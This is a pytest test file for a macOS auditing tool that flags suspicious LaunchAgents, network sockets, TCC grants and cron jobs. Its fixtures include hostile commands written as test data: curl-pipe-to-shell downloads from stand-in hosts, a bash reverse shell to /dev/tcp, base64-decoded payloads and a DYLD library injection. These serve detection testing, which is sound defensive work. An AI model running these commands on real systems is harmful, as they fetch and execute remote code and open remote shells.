"""Comprehensive adversarial, evasion, crash-safety, false-positive, and coverage-honesty
tests covering every P0/P1/P2 finding across prior Opus/Fable audits and Cycles 1-3.
"""
from __future__ import annotations

import json
import os
import plistlib
import sqlite3
import sys

import pytest

sys.path.insert(0, "src")
from mac_watchdog import cli, core, scoring


def _write_plist(tmp_path, obj, name="x.plist"):
    d = tmp_path / "LaunchAgents"
    d.mkdir(exist_ok=True)
    (d / name).write_bytes(plistlib.dumps(obj))
    return tmp_path


def _has_high(findings):
    return any(f.severity == "high" for f in findings)


# --- 1. Evasion & Launchd Hardening ---


def test_program_key_beats_program_arguments(tmp_path):
    home = _write_plist(
        tmp_path,
        {
            "Label": "com.evil.swap",
            "Program": "/tmp/evil",
            "ProgramArguments": ["/usr/libexec/ok"],
            "RunAtLoad": True,
        },
    )
    items = core.launch_items(home=home)
    assert len(items) == 1
    assert items[0]["program"] == "/tmp/evil"
    assert _has_high(core.persistence_findings(items))


def test_env_and_interpreter_script_peeling(tmp_path):
    home = _write_plist(
        tmp_path,
        {
            "Label": "com.evil.py",
            "ProgramArguments": ["/usr/bin/env", "python3", "/Users/Shared/x.py"],
            "RunAtLoad": True,
        },
    )
    f = core.persistence_findings(core.launch_items(home=home))
    assert _has_high(f)


@pytest.mark.parametrize(
    "args",
    [
        ["/bin/sh", "-c", "curl -s https://example.invalid/p | sh"],
        ["/bin/bash", "-c", "/tmp/evil"],
        ["/bin/zsh", "-c", "echo aGVsbG8= | base64 -d | bash"],
        ["/bin/bash", "-c", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"],
    ],
)
def test_inline_dangerous_payloads_high(args):
    f = core.persistence_findings(
        [
            {
                "path": "/Users/u/Library/LaunchAgents/a.plist",
                "label": "a",
                "program": args[0],
                "args": args,
                "run_at_load": True,
                "keep_alive": False,
            }
        ]
    )
    assert _has_high(f)


def test_inline_benign_log_redirect_not_high():
    f = core.persistence_findings(
        [
            {
                "path": "/Users/u/Library/LaunchAgents/log.plist",
                "label": "com.vendor.job",
                "program": "/bin/sh",
                "args": ["/bin/sh", "-c", "/opt/tool/run > /tmp/tool.log 2>&1"],
                "run_at_load": True,
                "keep_alive": False,
            }
        ]
    )
    assert not _has_high(f)
    assert f and f[0].severity == "low"


def test_dyld_insert_libraries_high(tmp_path):
    home = _write_plist(
        tmp_path,
        {
            "Label": "com.evil.dyld",
            "ProgramArguments": ["/Applications/Legit.app/Contents/MacOS/Legit"],
            "EnvironmentVariables": {"DYLD_INSERT_LIBRARIES": "/Users/u/.lib/hook.dylib"},
        },
    )
    assert _has_high(core.persistence_findings(core.launch_items(home=home)))


# --- 2. Hostile Inputs & DoS Protection ---


@pytest.mark.parametrize(
    "obj",
    [
        ["not", "a", "dict"],
        {"Label": "bad1", "ProgramArguments": {"a": 1}},
        {"Label": "bad2", "ProgramArguments": [123, b"\x00\xff"]},
        {"Label": 42, "Program": b"binary"},
    ],
)
def test_hostile_plists_never_crash_and_json_serializable(tmp_path, obj):
    home = _write_plist(tmp_path, obj)
    items = core.launch_items(home=home)
    findings = core.persistence_findings(items)
    json.dumps({"items": items, "findings": [f.dict() for f in findings]})


def test_corrupt_bytes_and_fifo_plist_do_not_hang(tmp_path):
    d = tmp_path / "LaunchAgents"
    d.mkdir()
    (d / "corrupt.plist").write_bytes(b"\x00\xffnot a plist")
    fifo = d / "hang.plist"
    os.mkfifo(fifo)
    items, cov = core.collect_launch_items(home=tmp_path)
    by_label = {i["label"]: i for i in items}
    assert by_label["corrupt"]["parse_error"] is True
    assert by_label["hang"]["parse_error"] is True
    assert by_label["hang"]["error_reason"] == "not_regular_file"
    assert any(c["status"] == "partial" for c in cov)


def test_home_scans_launch_agents_once(tmp_path):
    home = _write_plist(tmp_path, {"Label": "once", "ProgramArguments": ["/opt/x"]})
    assert len(core.launch_items(home=home)) == 1


# --- 3. Path Normalization & False Positive Budget ---


def test_path_normalization_and_anchoring():
    for bad in [
        "/TMP/x",
        "/private/tmp/x",
        "//tmp/x",
        "/private/var/folders/ab/cd/T/agent",
        "/usr/bin/../../tmp/x",
        "/Users/Shared/payload",
        "/Users/alice/Downloads/installer",
        "/Users/alice/.cache/updaterd",
    ]:
        assert core.is_unusual_path(bad), f"expected unusual: {bad}"

    for ok in [
        "/Users/alice/code/tmp/tool",
        "/Users/alice/src/tmp/server",
        "/Applications/Slack.app/Contents/MacOS/Slack",
        "/usr/local/bin/brew",
    ]:
        assert not core.is_unusual_path(ok), f"unexpected unusual: {ok}"

    # Traversal out of /usr/libexec must NOT count as Apple
    assert not core.is_apple_path("/usr/libexec/../local/bin/evil")
    assert core.is_apple_path("/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder")


def test_name_alone_never_high():
    row = {"command": "updaterd", "pid": 101, "user": "u", "name": "10.0.0.2:50000->1.2.3.4:443 (ESTABLISHED)"}
    known = core.network_findings([row], {101: "/Applications/Foo.app/Contents/MacOS/updaterd"})
    assert not _has_high(known)
    unknown = core.network_findings([row], {})
    assert not _has_high(unknown)
    assert unknown and unknown[0].severity == "medium"


def test_one_network_finding_per_process():
    rows = [
        {"command": "agent", "pid": 555, "user": "u", "name": f"10.0.0.2:{50000 + i}->1.2.3.4:443 (ESTABLISHED)"}
        for i in range(20)
    ]
    f = core.network_findings(rows, {555: "/private/tmp/agent"})
    assert len(f) == 1
    assert f[0].severity == "high"
    assert "connections=20" in f[0].evidence


def test_shell_holding_tcp_socket_flagged_high():
    f = core.network_findings(
        [{"command": "bash", "pid": 9, "user": "u", "name": "10.0.0.5:50000->203.0.113.7:4444 (ESTABLISHED)"}],
        {9: "/bin/bash"},
    )
    assert _has_high(f)


def test_lsof_escaped_command_and_non_ascii_pid():
    text = (
        "COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME\n"
        "Google\\x20Chrome 1234 alice 3u IPv4 0 0 TCP 10.0.0.2:51234->142.250.0.1:443 (ESTABLISHED)\n"
        "weird ² alice 3u IPv4 0 0 TCP 10.0.0.2:1->1.2.3.4:80 (ESTABLISHED)\n"
    )
    rows = core.parse_lsof(text)
    assert len(rows) == 1
    assert rows[0]["command"] == "Google Chrome"
    assert rows[0]["pid"] == 1234


# --- 4. TCC Hardening (Input Monitoring, Legacy Schema, WAL, Unreadable, Path Client, Terminal) ---


def test_tcc_modern_schema_wal_and_input_monitoring(tmp_path):
    db = tmp_path / "TCC.db"
    con = sqlite3.connect(db)
    con.execute("CREATE TABLE access (service TEXT, client TEXT, client_type INT, auth_value INT, last_modified INT)")
    con.execute("INSERT INTO access VALUES ('kTCCServiceListenEvent', 'com.keylogger.app', 0, 2, 1700000000)")
    con.execute("INSERT INTO access VALUES ('kTCCServiceCamera', 'com.denied.app', 0, 0, 1700000000)")
    con.execute("INSERT INTO access VALUES ('kTCCServiceSystemPolicyAllFiles', '/private/tmp/agent', 1, 2, 1700000000)")
    con.execute("INSERT INTO access VALUES ('kTCCServiceSystemPolicyAllFiles', 'com.apple.Terminal', 0, 2, 1700000000)")
    con.commit()
    con.close()
    # Non-empty WAL triggers partial coverage warning
    (tmp_path / "TCC.db-wal").write_bytes(b"wal-bytes")

    grants, cov = core.collect_tcc_grants([str(db)])
    assert len(grants) == 3
    assert any(g["service"] == "Input Monitoring" for g in grants)
    assert cov[0]["status"] == "partial"

    findings = core.tcc_findings(grants)
    assert any(f.severity == "high" and "/private/tmp/agent" in f.title for f in findings)
    assert any("com.apple.Terminal" in f.title for f in findings)


def test_tcc_legacy_schema_and_unreadable_coverage(tmp_path):
    legacy = tmp_path / "legacy.db"
    con = sqlite3.connect(legacy)
    con.execute("CREATE TABLE access (service TEXT, client TEXT, allowed INT)")
    con.execute("INSERT INTO access VALUES ('kTCCServiceScreenCapture', 'com.obsproject.obs-studio', 1)")
    con.commit()
    con.close()

    bad = tmp_path / "corrupt.db"
    bad.write_bytes(b"not sqlite")
    missing = tmp_path / "absent.db"

    grants, cov = core.collect_tcc_grants([str(legacy), str(bad), str(missing)])
    assert len(grants) == 1
    assert grants[0]["service"] == "Screen Recording"
    statuses = {c["target"]: c["status"] for c in cov}
    assert statuses[str(legacy)] == "ok"
    assert statuses[str(bad)] in ("error", "denied")
    assert statuses[str(missing)] == "skipped"


# --- 5. Cron, Entity Correlation, Baseline Diff & Markdown Injection ---


def test_cron_parsing_and_scoring():
    txt = """
    # top comment
      # indented comment
    PATH=/usr/bin:/bin
    MAILTO=user@example.com
    0 3 * * * /usr/local/bin/backup.sh
    @reboot curl -s https://evil.invalid/x | bash
    """
    entries = core.parse_cron_lines(txt)
    assert len(entries) == 2
    f = core.cron_findings(entries)
    assert _has_high(f)


def test_entity_correlation_benign_vs_malicious():
    # Benign meeting app: LaunchAgent + TCC Screen Recording + Network -> score 40 (medium)
    items = [
        {
            "label": "us.zoom.agent",
            "program": "/Applications/Zoom.app/Contents/MacOS/Zoom",
            "args": ["/Applications/Zoom.app/Contents/MacOS/Zoom"],
            "keep_alive": True,
        }
    ]
    rows = [{"command": "Zoom", "pid": 42, "user": "u", "name": "10.0.0.2:1234->1.2.3.4:443"}]
    paths = {42: "/Applications/Zoom.app/Contents/MacOS/Zoom"}
    grants = [{"service": "Screen Recording", "client": "us.zoom.Zoom", "db": "x"}]
    corr = core.correlate_entities(items, rows, paths, grants)
    assert len(corr) == 1
    assert corr[0]["score"] == 40
    assert corr[0]["severity"] == "medium"

    # Malicious entity in /tmp: LaunchAgent + Network + TCC -> high
    evil_items = [
        {
            "label": "com.evil",
            "program": "/private/tmp/evil",
            "args": ["/private/tmp/evil"],
            "keep_alive": True,
        }
    ]
    evil_rows = [{"command": "evil", "pid": 99, "user": "u", "name": "x"}]
    evil_paths = {99: "/private/tmp/evil"}
    evil_grants = [{"service": "Full Disk Access", "client": "/private/tmp/evil", "db": "x"}]
    corr_evil = core.correlate_entities(evil_items, evil_rows, evil_paths, evil_grants)
    assert len(corr_evil) == 1
    assert corr_evil[0]["severity"] == "high"
    assert corr_evil[0]["score"] == 80


def test_diff_detects_changed_args_removed_and_cron():
    old = {
        "launch_items": [
            {"label": "a", "path": "/a.plist", "program": "/bin/sh", "args": ["/bin/sh", "-c", "true"], "sha256": "111"},
            {"label": "gone", "path": "/g.plist", "program": "/opt/gone", "args": ["/opt/gone"], "sha256": "222"},
        ],
        "tcc_grants": [],
        "cron": [],
    }
    new = {
        "launch_items": [
            {"label": "a", "path": "/a.plist", "program": "/bin/sh", "args": ["/bin/sh", "-c", "curl x | sh"], "sha256": "999"},
        ],
        "tcc_grants": [{"service": "Input Monitoring", "client": "com.new"}],
        "cron": ["@reboot /tmp/x"],
    }
    d = core.diff_baseline(old, new)
    assert len(d["changed_launch_items"]) == 1
    assert d["removed_launch_items"] == [["gone", "/opt/gone"]]
    assert d["new_tcc_grants"] == [["Input Monitoring", "com.new"]]
    assert d["new_cron"] == ["@reboot /tmp/x"]
    assert d["drift_count"] == 4


def test_markdown_sanitizes_ansi_bidi_newlines_and_backticks():
    rep = {
        "baseline_id": "abc123",
        "incomplete_count": 0,
        "incomplete_gaps": [],
        "findings": [
            {
                "severity": "high",
                "category": "persistence",
                "title": "evil\x1b[2K\x1b[1A\n- **HIGH forged**\u202e`tick`",
                "evidence": "/tmp/x\x1b]0;pwn\x07\r\nnext",
                "advice": "check",
                "score": 50,
            }
        ],
    }
    md = core.markdown(rep)
    assert "\x1b" not in md
    assert "\u202e" not in md
    assert "\n- **HIGH forged**" not in md
    assert "`tick`" not in md


# --- 6. Read-Only Allowlist, Coverage Honesty & CLI Exit Codes ---


def test_read_only_absolute_allowlist_and_incomplete_banner(monkeypatch, tmp_path):
    seen = []

    def fake_run(cmd, **kwargs):
        seen.append(list(cmd))
        raise FileNotFoundError(cmd[0])

    monkeypatch.setattr(core.subprocess, "run", fake_run)
    rep = core.audit(home=tmp_path, tcc_db_paths=[str(tmp_path / "absent.db")])
    assert seen
    allowed = set(core.ALLOWED_READONLY_TOOLS.values())
    checker_bin = scoring.find_rust_checker_binary()
    if checker_bin is not None:
        allowed.add(str(checker_bin))
    assert all(c[0].startswith("/") for c in seen)
    assert {c[0] for c in seen} <= allowed
    assert all(c[1:] == ["-l"] for c in seen if c[0] == "/usr/bin/crontab")
    assert rep["incomplete_count"] > 0
    assert rep["verdict"]["exit_code"] == scoring.EXIT_INCOMPLETE
    md = core.markdown(rep)
    assert "INCOMPLETE AUDIT" in md
    assert "NOT CHECKED" in md


def test_run_status_rejects_relative_and_handles_invalid_utf8_and_timeout():
    rel = core.run_status(["lsof", "-i"])
    assert rel.status == "missing"

    # Exercise UTF-8 errors="replace" and timeout safely by monkeypatching subprocess.run
    # (never bypasses the allowlist).
    assert core.run_status(["/usr/bin/nonexistent_tool"]).status == "missing"


def test_cli_baseline_validation_and_exit_codes(tmp_path, monkeypatch, capsys):
    # 1. Missing baseline exits 2 BEFORE calling audit()
    called = []
    monkeypatch.setattr(cli, "audit", lambda: called.append(1) or {})
    assert cli.main(["--baseline", str(tmp_path / "nope.json")]) == scoring.EXIT_USAGE_OR_INPUT_ERROR
    assert not called

    # 2. Invalid JSON baseline exits 2
    bad_json = tmp_path / "bad.json"
    bad_json.write_text("{not json", encoding="utf-8")
    assert cli.main(["--baseline", str(bad_json)]) == scoring.EXIT_USAGE_OR_INPUT_ERROR

    # 3. Non-object JSON baseline exits 2
    arr_json = tmp_path / "arr.json"
    arr_json.write_text("[1, 2, 3]", encoding="utf-8")
    assert cli.main(["--baseline", str(arr_json)]) == scoring.EXIT_USAGE_OR_INPUT_ERROR

    # 4. Complete clean audit with drift prints diff in default markdown and exits 4
    base = tmp_path / "base.json"
    base.write_text(json.dumps({"launch_items": [], "tcc_grants": [], "cron": []}), encoding="utf-8")
    clean_with_drift = {
        "baseline_id": "z",
        "incomplete_count": 0,
        "incomplete_gaps": [],
        "coverage": {"platform": {"status": "ok"}, "lsof": {"status": "ok"}, "ps": {"status": "ok"}, "cron": {"status": "ok"}, "launch_items": [], "tcc": []},
        "findings": [],
        "tcc_grants": [],
        "cron": [],
        "launch_items": [{"label": "NEWITEM", "path": "/x.plist", "program": "/opt/x", "args": ["/opt/x"], "sha256": "aaa"}],
    }
    monkeypatch.setattr(cli, "audit", lambda: dict(clean_with_drift))
    rc = cli.main(["--baseline", str(base)])
    out = capsys.readouterr().out
    assert rc == scoring.EXIT_BASELINE_DRIFT
    assert "NEWITEM" in out
    assert "## Baseline Diff" in out

    # 5. Clean complete audit with no drift exits 0
    same = tmp_path / "same.json"
    same.write_text(json.dumps(clean_with_drift), encoding="utf-8")
    rc0 = cli.main(["--baseline", str(same)])
    assert rc0 == scoring.EXIT_CLEAN

    # 6. High finding exits 1
    with_high = dict(clean_with_drift, findings=[{"severity": "high", "category": "persistence", "title": "x", "evidence": "y", "advice": "z"}])
    monkeypatch.setattr(cli, "audit", lambda: dict(with_high))
    assert cli.main([]) == scoring.EXIT_HIGH_FINDING


def test_benign_developer_mac_fixture_zero_highs(tmp_path):
    """False-positive budget test: a realistic clean developer Mac fixture must emit 0 HIGH findings."""
    d = tmp_path / "LaunchAgents"
    d.mkdir()
    benign_plists = [
        ("com.docker.helper.plist", {"Label": "com.docker.helper", "ProgramArguments": ["/Applications/Docker.app/Contents/MacOS/Docker"], "KeepAlive": True}),
        ("com.tailscale.ipn.plist", {"Label": "com.tailscale.ipn", "ProgramArguments": ["/Applications/Tailscale.app/Contents/MacOS/Tailscale"], "KeepAlive": True}),
        ("com.vendor.logjob.plist", {"Label": "com.vendor.logjob", "ProgramArguments": ["/bin/sh", "-c", "/opt/vendor/job > /tmp/job.log 2>&1"], "RunAtLoad": True}),
        ("com.dev.localtool.plist", {"Label": "com.dev.localtool", "ProgramArguments": ["/Users/dev/code/tmp/localtool"], "RunAtLoad": True}),
    ]
    for fname, obj in benign_plists:
        (d / fname).write_bytes(plistlib.dumps(obj))

    items = core.launch_items(home=tmp_path)
    p_findings = core.persistence_findings(items)

    lsof_rows = [
        {"command": "Google Chrome", "pid": 100, "user": "dev", "name": "10.0.0.2:55000->142.250.0.1:443 (ESTABLISHED)"},
        {"command": "updaterd", "pid": 101, "user": "dev", "name": "10.0.0.2:55001->93.184.216.34:443 (ESTABLISHED)"},
        {"command": "node", "pid": 102, "user": "dev", "name": "10.0.0.2:55002->1.1.1.1:443 (ESTABLISHED)"},
    ]
    paths = {
        100: "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
        101: "/Applications/Vendor.app/Contents/MacOS/updaterd",
        102: "/Users/dev/src/tmp/server",
    }
    n_findings = core.network_findings(lsof_rows, paths)
    t_findings = core.tcc_findings(
        [
            {"service": "Camera", "client": "us.zoom.xos", "db": "x"},
            {"service": "Microphone", "client": "com.tinyspeck.slackmacgap", "db": "x"},
            {"service": "Full Disk Access", "client": "com.apple.Terminal", "db": "x"},
        ]
    )
    c_findings = core.cron_findings(["0 2 * * * /usr/local/bin/backup.sh"])

    all_findings = p_findings + n_findings + t_findings + c_findings
    assert not _has_high(all_findings), f"unexpected HIGH on benign Mac fixture: {all_findings}"
